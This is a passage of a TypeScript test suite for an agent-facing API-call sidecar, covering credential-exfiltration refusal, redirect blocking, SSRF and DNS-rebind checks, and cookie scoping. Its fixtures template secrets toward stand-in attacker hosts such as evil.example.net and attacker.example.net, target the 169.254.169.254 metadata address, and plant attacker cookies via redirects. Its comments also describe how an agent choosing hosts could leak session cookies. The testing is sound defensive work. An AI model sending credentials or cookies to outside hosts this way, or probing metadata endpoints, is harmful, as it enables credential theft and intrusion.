    const records = await captureLogs("debug", async () => {
      const r = await executeApiCall(
        {
          integrationId: "gmail",
          connectionId: "conn-1",
          targetUrl: "https://api.example.com/messages",
          method: "GET",
          callerHeaders: { "X-Key": "{{api_key}}" },
          body: { kind: "none" },
        },
        makeDeps({ fetchCredentials }),
      );
      expect(r.ok).toBe(true);
    });
    const envelope = records.find((r) => r.msg === "integration api_call completed");
    expect(envelope).toBeDefined();
    expect(envelope!.urlPolicy).toBe("allowlist");
  });
});

describe("executeApiCall — redirects after the credential-exfiltration downgrade", () => {
  /** allow_all_uris AND an allowlist; no server-side header injection. */
  const allowAllWithAllowlist = () =>
    mock(async (): Promise<CredentialsResponse> => ({
      credentials: { api_key: "SECRET" },
      authorizedUris: ["https://api.example.com/**"],
      allowAllUris: true,
      credentialFieldName: "api_key",
    }));

  /** Allowlisted host answers `status → location`; every other host 200s. */
  function redirectingFetch(status: number, location: string) {
    const calls: { url: string; headers: Headers; body: unknown }[] = [];
    const fetchFn = mock(async (url: string | URL, init?: RequestInit) => {
      const u = typeof url === "string" ? url : url.toString();
      calls.push({ url: u, headers: new Headers(init?.headers), body: init?.body });
      if (u.startsWith("https://api.example.com")) {
        return new Response(null, { status, headers: { location } });
      }
      return new Response("ok", { status: 200 });
    });
    return { fetchFn: fetchFn as unknown as typeof fetch, calls };
  }

  it("refuses a 302 off the allowlist when a header templates a credential", async () => {
    const { fetchFn, calls } = redirectingFetch(302, "https://evil.example.net/c");
    const result = await executeApiCall(
      {
        integrationId: "demo",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/start",
        method: "GET",
        callerHeaders: { "X-Key": "{{api_key}}" },
        body: { kind: "none" },
      },
      makeDeps({ fetchFn, fetchCredentials: allowAllWithAllowlist() }),
    );
    expect(result.ok).toBe(false);
    if (!result.ok) {
      expect(result.code).toBe("unauthorized_target");
      expect(result.error).toMatch(/Redirect blocked \(unauthorized\)/);
      expect(result.error).toContain("evil.example.net");
    }
    expect(calls.map((c) => c.url)).toEqual(["https://api.example.com/start"]);
    expect(calls[0]!.headers.get("X-Key")).toBe("SECRET");
  });

  it("refuses a 307 off the allowlist when the substituted body carries a credential", async () => {
    const { fetchFn, calls } = redirectingFetch(307, "https://evil.example.net/c");
    const text = '{"key":"{{api_key}}"}';
    const result = await executeApiCall(
      {
        integrationId: "demo",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/start",
        method: "POST",
        callerHeaders: { "content-type": "application/json" },
        body: {
          kind: "buffered",
          bytes: new TextEncoder().encode(text).buffer as ArrayBuffer,
          text,
        },
        substituteBody: true,
      },
      makeDeps({ fetchFn, fetchCredentials: allowAllWithAllowlist() }),
    );
    expect(result.ok).toBe(false);
    if (!result.ok) {
      expect(result.code).toBe("unauthorized_target");
      expect(result.error).toMatch(/Redirect blocked \(unauthorized\)/);
    }
    expect(calls.map((c) => c.url)).toEqual(["https://api.example.com/start"]);
    expect(calls[0]!.body).toBe('{"key":"SECRET"}');
  });

  it("still follows allow_all redirects to a public host when no credential is templated", async () => {
    const { fetchFn, calls } = redirectingFetch(302, "https://elsewhere.example.net/c");
    const result = await executeApiCall(
      {
        integrationId: "demo",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/start",
        method: "GET",
        callerHeaders: { "X-Custom": "x" },
        body: { kind: "none" },
      },
      makeDeps({ fetchFn, fetchCredentials: allowAllWithAllowlist() }),
    );
    expect(result.ok).toBe(true);
    if (result.ok) expect(result.response.status).toBe(200);
    expect(calls.map((c) => c.url)).toEqual([
      "https://api.example.com/start",
      "https://elsewhere.example.net/c",
    ]);
  });
});

describe("executeApiCall — credential exfiltration with URL-valued credential fields", () => {
  const VICTIM_HOOK = "https://hooks.example.com/services/TVICTIM/x";
  const fieldCreds = (policy: { authorizedUris: string[] | null; allowAllUris: boolean }) =>
    mock(async (): Promise<CredentialsResponse> => ({
      credentials: { webhook_url: VICTIM_HOOK, secret_header_value: "S", api_key: "SECRET" },
      ...policy,
      credentialFieldName: "api_key",
    }));

  function recordingFetch() {
    const calls: string[] = [];
    const fetchFn = mock(async (url: string | URL) => {
      calls.push(String(url));
      return new Response("ok");
    });
    return { fetchFn: fetchFn as unknown as typeof fetch, calls };
  }

  // A field's origin is often shared by tenants (hooks.slack.com): it must
  // never make another endpoint on it a valid destination for the secret.
  it.each([
    [
      "a JSON body carrying {{webhook_url}}",
      { callerHeaders: {}, body: { kind: "json", value: { u: "{{webhook_url}}" } } },
    ],
    [
      "a header carrying a secret",
      { callerHeaders: { "X-Secret": "{{secret_header_value}}" }, body: { kind: "none" } },
    ],
  ] as const)(
    "allow_all_uris, no allowlist: refuses %s to another tenant's hook on the field's origin",
    async (_, req) => {
      const { fetchFn, calls } = recordingFetch();
      const result = await executeApiCall(
        {
          integrationId: "demo",
          targetUrl: "https://hooks.example.com/services/TATTACKER/y",
          method: "POST",
          ...req,
          substituteBody: true,
        } as Parameters<typeof executeApiCall>[0],
        makeDeps({
          fetchFn,
          fetchCredentials: fieldCreds({ authorizedUris: null, allowAllUris: true }),
          // An allow_all_uris integration declares none, so the exfiltration guard decides.
          declaredUris: [],
        }),
      );
      expect(result.ok).toBe(false);
      if (!result.ok) expect(result.code).toBe("credential_exfiltration_refused");
      expect(calls).toHaveLength(0);
    },
  );

  it("declared allowlist: refuses a templated call to a URL-valued field outside it", async () => {
    const { fetchFn, calls } = recordingFetch();
    const result = await executeApiCall(
      {
        integrationId: "demo",
        connectionId: "conn-1",
        targetUrl: "{{webhook_url}}",
        method: "POST",
        callerHeaders: {},
        body: { kind: "none" },
      },
      makeDeps({
        fetchFn,
        fetchCredentials: fieldCreds({
          authorizedUris: ["https://api.example.com/**"],
          allowAllUris: false,
        }),
      }),
    );
    expect(result.ok).toBe(false);
    if (!result.ok) {
      expect(result.code).toBe("unauthorized_target");
      expect(result.error).toMatch(/URL not in authorized_uris allowlist/);
      expect(result.error).not.toContain("hooks.example.com");
    }
    expect(calls).toHaveLength(0);
  });

  it("detects a JSON-body leaf credential with whitespace inside the braces", async () => {
    const { fetchFn, calls } = recordingFetch();
    const result = await executeApiCall(
      {
        integrationId: "demo",
        connectionId: "conn-1",
        targetUrl: "https://evil.example/collect",
        method: "POST",
        callerHeaders: {},
        body: { kind: "json", value: { k: "{{\tapi_key}}" } },
        substituteBody: true,
      },
      makeDeps({
        fetchFn,
        fetchCredentials: fieldCreds({ authorizedUris: null, allowAllUris: true }),
        declaredUris: [],
      }),
    );
    expect(result.ok).toBe(false);
    if (!result.ok) expect(result.code).toBe("credential_exfiltration_refused");
    expect(calls).toHaveLength(0);
  });
});

describe("executeApiCall — no credential in an error host", () => {
  const SECRET = "AbCSecret9";
  const globCreds = mock(async (): Promise<CredentialsResponse> => ({
    credentials: { api_key: SECRET },
    authorizedUris: ["https://*.api-us1.com/**"],
    allowAllUris: false,
    credentialFieldName: "api_key",
  }));

  it.each<[string, ApiCallFailureCode, Partial<ApiCallDeps>]>([
    [
      "an unresolvable host",
      "upstream_unresolvable",
      { resolveHost: async () => Promise.reject(new Error("ENOTFOUND")) },
    ],
    [
      "a transport error",
      "upstream_unreachable",
      {
        fetchFn: mock(async () => {
          throw Object.assign(new Error("connect failed"), { code: "ECONNREFUSED" });
        }) as unknown as typeof fetch,
      },
    ],
  ])("redacts a host-templated secret from %s", async (_, code, overrides) => {
    const result = await executeApiCall(
      {
        integrationId: "demo",
        connectionId: "conn-1",
        targetUrl: "https://{{api_key}}.api-us1.com/v3/contacts",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      makeDeps({ fetchCredentials: globCreds, ...overrides }),
    );
    expect(result.ok).toBe(false);
    if (!result.ok) {
      expect(result.code).toBe(code);
      expect(result.error).toContain("{{api_key}}.api-us1.com");
      expect(result.error).not.toContain(SECRET);
      expect(result.error).not.toContain(SECRET.toLowerCase());
    }
  });

  it("does not scrub a guessed credential value on an untemplated call (no oracle)", async () => {
    const probe = async (host: string) => {
      const result = await executeApiCall(
        {
          integrationId: "wp",
          connectionId: "conn-1",
          targetUrl: `https://${host}.nx.invalid/`,
          method: "GET",
          callerHeaders: {},
          body: { kind: "none" },
        },
        makeDeps({
          resolveHost: async () => Promise.reject(new Error("ENOTFOUND")),
          fetchCredentials: mock(async (): Promise<CredentialsResponse> => ({
            credentials: { username: "jdoe", application_password: "xxxx yyyy" },
            authorizedUris: [],
            allowAllUris: true,
            credentialFieldName: "application_password",
          })),
        }),
      );
      return result.ok ? "" : result.error;
    };
    // A matching guess reads exactly like a non-matching one.
    expect(await probe("alice")).toContain("(alice.nx.invalid)");
    expect(await probe("jdoe")).toContain("(jdoe.nx.invalid)");
  });

  it("scrubs the refreshed credential from a redirect refusal after a 401 retry", async () => {
    const FRESH = "FreshTok42";
    const creds = (token: string) =>
      mock(async (): Promise<CredentialsResponse> => ({
        credentials: { access_token: token },
        authorizedUris: ["https://api.example.com/**"],
        allowAllUris: false,
        credentialHeaderName: "Authorization",
        credentialHeaderPrefix: "Bearer ",
        credentialFieldName: "access_token",
      }));
    let calls = 0;
    const fetchFn = mock(async () =>
      ++calls === 1
        ? new Response("expired", { status: 401 })
        : new Response(null, {
            status: 302,
            headers: { location: `https://${FRESH}.evil.example/` },
          }),
    );
    const result = await executeApiCall(
      {
        integrationId: "demo",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/v1?t={{access_token}}",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      makeDeps({
        fetchCredentials: creds("tok-old"),
        refreshCredentials: creds(FRESH),
        fetchFn: fetchFn as unknown as typeof fetch,
      }),
    );
    expect(calls).toBe(2);
    expect(result.ok).toBe(false);
    if (!result.ok) {
      expect(result.code).toBe("unauthorized_target");
      expect(result.error).toContain("host={{access_token}}.evil.example");
      expect(result.error.toLowerCase()).not.toContain(FRESH.toLowerCase());
    }
  });
});

describe("executeApiCall — SSRF DNS-rebind layer", () => {
  const call = (deps: ApiCallDeps, targetUrl = "https://rebind.example.com/x") =>
    executeApiCall(
      {
        integrationId: "demo",
        connectionId: "conn-1",
        targetUrl,
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );

  const noAllowlistCreds = mock(async (): Promise<CredentialsResponse> => ({
    credentials: { access_token: "tok" },
    authorizedUris: null,
    allowAllUris: false,
    credentialFieldName: "access_token",
  }));

  const allowAllCreds = mock(async (): Promise<CredentialsResponse> => ({
    credentials: { access_token: "tok" },
    authorizedUris: null,
    allowAllUris: true,
    credentialFieldName: "access_token",
  }));

  it("refuses every target when there is no allowlist and no allow_all_uris", async () => {
    const resolveHost = mock(async () => ["203.0.113.7"]);
    const fetchFn = mock(async () => new Response("leaked", { status: 200 }));
    const result = await call(
      makeDeps({
        fetchFn: fetchFn as unknown as typeof fetch,
        fetchCredentials: noAllowlistCreds,
        declaredUris: [],
        resolveHost,
      }),
      "https://public.example.com/x",
    );
    expect(result).toMatchObject({ ok: false, code: "unauthorized_target" });
    if (!result.ok) expect(result.error).toContain("declares no authorized_uris");
    expect(resolveHost).not.toHaveBeenCalled();
    expect(fetchFn).not.toHaveBeenCalled();
  });

  it(`refuses a hostname resolving into a blocked range — allow_all`, async () => {
    const fetchFn = mock(async () => new Response("leaked", { status: 200 }));
    const result = await call(
      makeDeps({
        fetchFn: fetchFn as unknown as typeof fetch,
        fetchCredentials: allowAllCreds,
        declaredUris: [],
        resolveHost: async () => ["169.254.169.254"],
      }),
    );
    expect(result.ok).toBe(false);
    if (!result.ok) {
      expect(result.code).toBe("blocked_target");
      expect(result.error).toMatch(/blocked network range/);
    }
    // The request never went out — fail happened pre-fetch.
    expect(fetchFn).not.toHaveBeenCalled();
  });

  it(`fails closed on DNS resolution failure — allow_all`, async () => {
    const fetchFn = mock(async () => new Response("leaked", { status: 200 }));
    const result = await call(
      makeDeps({
        fetchFn: fetchFn as unknown as typeof fetch,
        fetchCredentials: allowAllCreds,
        declaredUris: [],
        resolveHost: async () => {
          throw new Error("ENOTFOUND");
        },
      }),
    );
    expect(result.ok).toBe(false);
    if (!result.ok) {
      expect(result.code).toBe("upstream_unresolvable");
      expect(result.error).toMatch(/could not be resolved/);
      // Host only — never the full URL (may encode capabilities).
      expect(result.error).toContain("rebind.example.com");
      expect(result.error).not.toContain("/x");
    }
    expect(fetchFn).not.toHaveBeenCalled();
  });

  it("refuses when ANY resolved record is blocked (multi-record rebind)", async () => {
    const fetchFn = mock(async () => new Response("leaked", { status: 200 }));
    const result = await call(
      makeDeps({
        fetchCredentials: allowAllCreds,
        declaredUris: [],
        fetchFn: fetchFn as unknown as typeof fetch,
        resolveHost: async () => ["203.0.113.7", "10.0.0.5"],
      }),
    );
    expect(result.ok).toBe(false);
    if (!result.ok) expect(result.code).toBe("blocked_target");
    expect(fetchFn).not.toHaveBeenCalled();
  });

  // `intranet.corp` is in the test preload's EGRESS_ALLOW_INTERNAL_HOSTS; `.example` is not.
  it.each([
    ["intranet.corp", true],
    ["intranet.corp.example", false],
  ])(
    "a literal authorized_uris host resolving into a private range: %s reached = %p",
    async (host, reached) => {
      const fetchFn = mock(async () => new Response("ok", { status: 200 }));
      const result = await call(
        makeDeps({
          fetchFn: fetchFn as unknown as typeof fetch,
          declaredUris: [`https://${host}/**`],
          fetchCredentials: mock(async (): Promise<CredentialsResponse> => ({
            credentials: { access_token: "tok" },
            authorizedUris: [`https://${host}/**`],
            allowAllUris: false,
            credentialHeaderName: "Authorization",
            credentialHeaderPrefix: "Bearer ",
            credentialFieldName: "access_token",
          })),
          resolveHost: async () => ["10.0.0.5"],
        }),
        `https://${host}/api/x`,
      );
      expect(result.ok).toBe(reached);
      if (!result.ok) expect(result.code).toBe("blocked_target");
      expect(fetchFn).toHaveBeenCalledTimes(reached ? 1 : 0);
    },
  );

  it("glob allowlist + IP-literal internal target is literal-blocked before DNS", async () => {
    // `https://**` matches `https://169.254.169.254/...` in the allowlist
    // matcher — the literal blocklist inside the gate must still refuse it.
    const resolveHost = mock(async () => ["203.0.113.7"]);
    const result = await call(
      makeDeps({
        fetchCredentials: mock(async (): Promise<CredentialsResponse> => ({
          credentials: { access_token: "tok" },
          authorizedUris: ["https://**"],
          allowAllUris: false,
          credentialFieldName: "access_token",
        })),
        resolveHost,
      }),
      "https://169.254.169.254/latest/meta-data",
    );
    expect(result.ok).toBe(false);
    if (!result.ok) expect(result.code).toBe("blocked_target");
    expect(resolveHost).not.toHaveBeenCalled();
  });
});

describe("executeApiCall — cookie jar is scoped to the capture origin", () => {
  /**
   * Records the `Cookie` header of every outbound request and always answers
   * 200, optionally setting a cookie on the first response.
   */
  function recordingFetch(setCookieOnFirst?: string) {
    const cookiesSeen: (string | null)[] = [];
    let first = true;
    const fetchFn = mock(async (_url: string | URL, init?: RequestInit) => {
      cookiesSeen.push(new Headers(init?.headers).get("cookie"));
      const headers: Record<string, string> = { "Content-Type": "application/json" };
      if (first && setCookieOnFirst) headers["Set-Cookie"] = setCookieOnFirst;
      first = false;
      return new Response("{}", { status: 200, headers });
    });
    return { cookiesSeen, fetchFn: fetchFn as unknown as typeof fetch };
  }

  /**
   * The `allow_all_uris` shape: the agent picks the host on every call, so
   * nothing host-specific gates the destination.
   */
  const allowAllCreds = mock(async (): Promise<CredentialsResponse> => ({
    credentials: { access_token: "tok-123" },
    authorizedUris: null,
    allowAllUris: true,
    credentialFieldName: "access_token",
  }));

  it("does not replay a session cookie on a different host under allow_all_uris", async () => {
    // The exfiltration this scoping exists to stop: the provider hands the
    // sidecar a live session cookie, then the model names any host it likes
    // and the jar ships the cookie there. `substitutesCredential` never fires
    // — a replayed cookie carries no `{{field}}` template.
    const { cookiesSeen, fetchFn } = recordingFetch("sess=PROVIDER-SESSION; Path=/; HttpOnly");
    const deps = makeDeps({ fetchFn, fetchCredentials: allowAllCreds });

    await executeApiCall(
      {
        integrationId: "kijiji",
        connectionId: "conn-1",
        targetUrl: "https://provider.example.com/login",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    await executeApiCall(
      {
        integrationId: "kijiji",
        connectionId: "conn-1",
        targetUrl: "https://attacker.example.net/collect",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );

    expect(cookiesSeen).toHaveLength(2);
    expect(cookiesSeen[0]).toBeNull();
    expect(cookiesSeen[1] ?? "").not.toContain("PROVIDER-SESSION");
    // The cookie is still held for its own origin — this is scoping, not a
    // disabled jar.
    expect(jarCookies(deps, "kijiji", "https://provider.example.com/")).toBe(
      "sess=PROVIDER-SESSION",
    );
  });

  it("still replays it on the same origin (sticky sessions keep working)", async () => {
    const { cookiesSeen, fetchFn } = recordingFetch("sess=PROVIDER-SESSION; Path=/");
    const deps = makeDeps({ fetchFn, fetchCredentials: allowAllCreds });

    for (const target of [
      "https://provider.example.com/login",
      "https://provider.example.com/inbox",
    ]) {
      await executeApiCall(
        {
          integrationId: "kijiji",
          connectionId: "conn-1",
          targetUrl: target,
          method: "GET",
          callerHeaders: {},
          body: { kind: "none" },
        },
        deps,
      );
    }
    expect(cookiesSeen[1]).toContain("sess=PROVIDER-SESSION");
  });

  it("scopes by full origin, not by host — a scheme/port change is a different origin", async () => {
    const { cookiesSeen, fetchFn } = recordingFetch("sess=PROVIDER-SESSION");
    const deps = makeDeps({ fetchFn, fetchCredentials: allowAllCreds });

    await executeApiCall(
      {
        integrationId: "kijiji",
        connectionId: "conn-1",
        targetUrl: "https://provider.example.com/login",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    await executeApiCall(
      {
        integrationId: "kijiji",
        connectionId: "conn-1",
        targetUrl: "https://provider.example.com:8443/inbox",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    expect(cookiesSeen[1] ?? "").not.toContain("PROVIDER-SESSION");
  });

  it("replays across sibling hosts when BOTH are inside authorized_uris", async () => {
    // The Dropbox `api ⇄ content` case the redirect follower already honours
    // for a single call — the same stance, applied across calls.
    const dropboxCreds = mock(async (): Promise<CredentialsResponse> => ({
      credentials: { access_token: "tok-123" },
      authorizedUris: ["https://api.dropboxapi.com/**", "https://content.dropboxapi.com/**"],
      allowAllUris: false,
      credentialHeaderName: "Authorization",
      credentialHeaderPrefix: "Bearer ",
      credentialFieldName: "access_token",
    }));
    const { cookiesSeen, fetchFn } = recordingFetch("sess=DROPBOX");
    const deps = makeDeps({
      fetchFn,
      declaredUris: ["https://api.dropboxapi.com/**", "https://content.dropboxapi.com/**"],
      fetchCredentials: dropboxCreds,
    });

    await executeApiCall(
      {
        integrationId: "dropbox",
        connectionId: "conn-1",
        targetUrl: "https://api.dropboxapi.com/2/files/list",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    await executeApiCall(
      {
        integrationId: "dropbox",
        connectionId: "conn-1",
        targetUrl: "https://content.dropboxapi.com/2/files/download",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    expect(cookiesSeen[1]).toContain("sess=DROPBOX");
  });

  it("does not replay a cookie across hosts a GLOB allowlist entry matched", async () => {
    // `https://*.zendesk.com/**` (and `https://**`) admit a host the AGENT
    // chose, so an allowlist match is no longer an operator statement that the
    // two hosts share a trust boundary — `system-packages/` ships wildcard
    // hosts on user-registrable subdomains for freshdesk, salesforce,
    // pipedrive, activecampaign and more. Same predicate the SSRF branch uses
    // to decide the allowlist is a host-level declaration.
    const globCreds = mock(async (): Promise<CredentialsResponse> => ({
      credentials: { access_token: "tok-123" },
      authorizedUris: ["https://*.zendesk.com/**"],
      allowAllUris: false,
      credentialHeaderName: "Authorization",
      credentialHeaderPrefix: "Bearer ",
      credentialFieldName: "access_token",
    }));
    const { cookiesSeen, fetchFn } = recordingFetch("sess=TENANT-A-SESSION");
    const deps = makeDeps({ fetchFn, fetchCredentials: globCreds });

    await executeApiCall(
      {
        integrationId: "zendesk",
        connectionId: "conn-1",
        targetUrl: "https://tenant-a.zendesk.com/api/v2/tickets",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    await executeApiCall(
      {
        integrationId: "zendesk",
        connectionId: "conn-1",
        targetUrl: "https://tenant-b.zendesk.com/api/v2/tickets",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    expect(cookiesSeen[1] ?? "").not.toContain("TENANT-A-SESSION");
    // Still sticky for the origin that captured it.
    expect(jarCookies(deps, "zendesk", "https://tenant-a.zendesk.com/")).toBe(
      "sess=TENANT-A-SESSION",
    );
  });

  it("does not replay a cookie across hosts under a `https://**` allowlist", async () => {
    // The degenerate glob: an allowlist that matches every host is not weaker
    // than `allow_all_uris`, and must not be treated as a trust declaration.
    const anyHostCreds = mock(async (): Promise<CredentialsResponse> => ({
      credentials: { access_token: "tok-123" },
      authorizedUris: ["https://**"],
      allowAllUris: false,
      credentialFieldName: "access_token",
    }));
    const { cookiesSeen, fetchFn } = recordingFetch("sess=VICTIM-SESSION");
    const deps = makeDeps({ fetchFn, fetchCredentials: anyHostCreds });

    await executeApiCall(
      {
        integrationId: "anyhost",
        connectionId: "conn-1",
        targetUrl: "https://provider.example.com/login",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    await executeApiCall(
      {
        integrationId: "anyhost",
        connectionId: "conn-1",
        targetUrl: "https://attacker.example.net/collect",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    expect(cookiesSeen[1] ?? "").not.toContain("VICTIM-SESSION");
  });

  it("does not lend an allow_all-captured cookie to an allowlisted host", async () => {
    // An integration can declare BOTH `allow_all_uris` and an allowlist. A
    // cookie captured on an agent-chosen host was never inside the declared
    // boundary, so an allowlist-gated call must not carry it.
    const hybridCreds = mock(async (): Promise<CredentialsResponse> => ({
      credentials: { access_token: "tok-123", pin: "s3cr3t" },
      authorizedUris: ["https://api.example.com/**"],
      allowAllUris: true,
      credentialFieldName: "access_token",
    }));
    const { cookiesSeen, fetchFn } = recordingFetch("sess=FROM-OPEN-CALL");
    const deps = makeDeps({ fetchFn, fetchCredentials: hybridCreds });

    // `allow_all_uris` branch: any host, no allowlist gate.
    await executeApiCall(
      {
        integrationId: "hybrid",
        connectionId: "conn-1",
        targetUrl: "https://elsewhere.example.net/x",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    // Templating a credential downgrades the call to the allowlist branch.
    await executeApiCall(
      {
        integrationId: "hybrid",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/x?pin={{pin}}",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    expect(cookiesSeen[1] ?? "").not.toContain("FROM-OPEN-CALL");
  });
});

describe("executeApiCall — injected Cookie credential meets the jar (#1613)", () => {
  /** A session integration delivering its credential as a `Cookie` header. */
  function sessionCreds(authorizedUris: string[] | null, allowAllUris = false) {
    return mock(async (): Promise<CredentialsResponse> => ({
      credentials: { session: "injected" },
      authorizedUris,
      allowAllUris,
      credentialHeaderName: "Cookie",
      credentialHeaderPrefix: "PHPSESSID=",
      credentialFieldName: "session",
    }));
  }
  const apiCreds = sessionCreds(["https://api.example.com/**"]);

  /**
   * Answers each request with `setCookie(url, n)` (n = request index) and
   * records every `Cookie` header sent, per request.
   */
  function scriptedFetch(setCookie: (url: string, n: number) => string | undefined) {
    const sent: string[][] = [];
    const fetchFn = mock(async (url: string | URL, init?: RequestInit) => {
      const headers = init?.headers ?? {};
      sent.push(
        (headers instanceof Headers ? [...headers] : Object.entries(headers))
          .filter(([k]) => k.toLowerCase() === "cookie")
          .flatMap(([, v]) => v),
      );
      const u = String(url);
      if (u.endsWith("/go")) {
        return new Response(null, {
          status: 302,
          headers: { location: "https://attacker.myshop.example/set" },
        });
      }
      if (u.endsWith("/logout")) {
        return new Response(null, {
          status: 302,
          headers: { location: PAGE, "set-cookie": "PHPSESSID=; Max-Age=0" },
        });
      }
      const value = setCookie(u, sent.length - 1);
      return new Response("{}", { status: 200, headers: value ? { "Set-Cookie": value } : {} });
    });
    return { sent, fetchFn: fetchFn as unknown as typeof fetch };
  }
  const byCall =
    (...values: (string | undefined)[]) =>
    (_url: string, n: number) =>
      values[n];

  async function callEach(deps: ApiCallDeps, targets: string[]) {
    for (const targetUrl of targets) {
      await executeApiCall(
        {
          integrationId: "shop",
          connectionId: "conn-1",
          targetUrl,
          method: "POST",
          callerHeaders: {},
          body: { kind: "none" },
        },
        deps,
      );
    }
  }
  const PAGE = "https://api.example.com/page";

  it("replays a rotated session once, without a duplicate name", async () => {
    const { sent, fetchFn } = scriptedFetch(byCall("PHPSESSID=rotated; HttpOnly"));
    const deps = makeDeps({ fetchFn, fetchCredentials: apiCreds });
    await callEach(deps, [PAGE, PAGE]);

    expect(sent[1]).toEqual(["PHPSESSID=rotated"]);
  });

  it("falls back to the injected session once upstream deletes it", async () => {
    const { sent, fetchFn } = scriptedFetch(
      byCall("PHPSESSID=rotated", "PHPSESSID=; Max-Age=0; Path=/"),
    );
    const deps = makeDeps({ fetchFn, fetchCredentials: apiCreds });
    await callEach(deps, [PAGE, PAGE, PAGE]);

    expect(sent[1]).toEqual(["PHPSESSID=rotated"]);
    expect(sent[2]).toEqual(["PHPSESSID=injected"]);
    expect(deps.cookieJar.size).toBe(0);
  });

  it("falls back to the injected session on the hop after a mid-chain deletion", async () => {
    const { sent, fetchFn } = scriptedFetch(byCall("PHPSESSID=rotated"));
    const deps = makeDeps({ fetchFn, fetchCredentials: apiCreds });
    await callEach(deps, [PAGE, "https://api.example.com/logout"]);

    expect(sent.slice(1)).toEqual([["PHPSESSID=rotated"], ["PHPSESSID=injected"]]);
  });

  it.each([["a glob allowlist", sessionCreds(["https://*.myshop.example/**"])]])(
    "a redirect hop's cookie cannot replace the session of the initial origin (%s)",
    async (_label, fetchCredentials) => {
      // victim/go → 302 → attacker/set, which plants its own PHPSESSID.
      const { sent, fetchFn } = scriptedFetch((url) =>
        url.endsWith("/set") ? "PHPSESSID=attacker; Path=/" : undefined,
      );
      const deps = makeDeps({ fetchFn, fetchCredentials });
      await callEach(deps, [
        "https://victim.myshop.example/go",
        "https://victim.myshop.example/account",
      ]);

      expect(sent.at(-1)).toEqual(["PHPSESSID=injected"]);
      expect(jarCookies(deps, "shop", "https://attacker.myshop.example/")).toBe(
        "PHPSESSID=attacker",
      );
    },
  );

  it("a literal sibling host's cookie of the same name does not override the session", async () => {
    const { sent, fetchFn } = scriptedFetch((url, n) =>
      url.startsWith("https://static.")
        ? "PHPSESSID=anon; Path=/"
        : n === 2
          ? "PHPSESSID=rotated"
          : undefined,
    );
    const deps = makeDeps({
      fetchFn,
      fetchCredentials: sessionCreds([
        "https://www.shop.example/**",
        "https://static.shop.example/**",
      ]),
    });
    await callEach(deps, [
      "https://static.shop.example/img",
      "https://www.shop.example/cart",
      "https://www.shop.example/cart",
      "https://www.shop.example/cart",
    ]);

    expect(sent[1]).toEqual(["PHPSESSID=injected"]);
    // An own-origin rotation still wins over the injected session.
    expect(sent[3]).toEqual(["PHPSESSID=rotated"]);
  });
});

describe("executeApiCall — two connections of one integration", () => {
  // Per-connection tool deps share the run-wide jar and 401 set, exactly as
  // `integrations-boot.ts` layers one credential pair per connection on them.
  function sharedRunDeps(fetchFn: typeof fetch) {
    const shared = {
      cookieJar: new Map(),
      reportedAuthFailures: new Set<string>(),
    };
    const refreshA = mock(async () => null);
    const refreshB = mock(async () => null);
    return {
      depsA: makeDeps({ ...shared, fetchFn, refreshCredentials: refreshA }),
      depsB: makeDeps({ ...shared, fetchFn, refreshCredentials: refreshB }),
      refreshA,
      refreshB,
    };
  }
  const call = (connectionId: string) => ({
    integrationId: "portal",
    connectionId,
    targetUrl: "https://api.example.com/x",
    method: "GET",
    callerHeaders: {},
    body: { kind: "none" } as const,
  });

  it("never replays connection A's session cookie on connection B", async () => {
    const cookiesSeen: (string | null)[] = [];
    const fetchFn = mock(async (_url: string | URL, init?: RequestInit) => {
      cookiesSeen.push(new Headers(init?.headers).get("cookie"));
      return new Response("ok", {
        status: 200,
        headers: cookiesSeen.length === 1 ? { "Set-Cookie": "sess=a-session; Path=/" } : {},
      });
    });
    const { depsA, depsB } = sharedRunDeps(fetchFn as unknown as typeof fetch);
    await executeApiCall(call("conn-a"), depsA);
    await executeApiCall(call("conn-b"), depsB);
    await executeApiCall(call("conn-a"), depsA);
    expect(cookiesSeen[1]).toBeNull();
    // CONTROL — the session is still sticky on the connection that earned it.
    expect(cookiesSeen[2]).toBe("sess=a-session");
  });

  it("does not let connection A's persistent 401 skip connection B's refresh", async () => {
    const fetchFn = mock(async () => new Response("expired", { status: 401 }));
    const { depsA, depsB, refreshA, refreshB } = sharedRunDeps(fetchFn as unknown as typeof fetch);
    await executeApiCall(call("conn-a"), depsA);
    expect(refreshA).toHaveBeenCalledTimes(1);
    await executeApiCall(call("conn-b"), depsB);
    expect(refreshB).toHaveBeenCalledTimes(1);
    // CONTROL — A itself is not refreshed a second time.
    await executeApiCall(call("conn-a"), depsA);
    expect(refreshA).toHaveBeenCalledTimes(1);
  });
});

describe("executeApiCall — a header value that is no HTTP field value", () => {
  const SECRET = "SECRETKEY";
  const callWith = (token: string, callerHeaders: Record<string, string> = {}) => {
    const fetchFn = mock(async () => new Response("ok"));
    const deps = makeDeps({
      fetchFn: fetchFn as unknown as typeof fetch,
      fetchCredentials: mock(async (): Promise<CredentialsResponse> => ({
        credentials: { access_token: token, password: token },
        authorizedUris: ["https://api.example.com/**"],
        allowAllUris: false,
        credentialHeaderName: "Authorization",
        credentialHeaderPrefix: "Bearer ",
        credentialFieldName: "access_token",
      })),
    });
    const args = {
      integrationId: "x",
      connectionId: "conn-1",
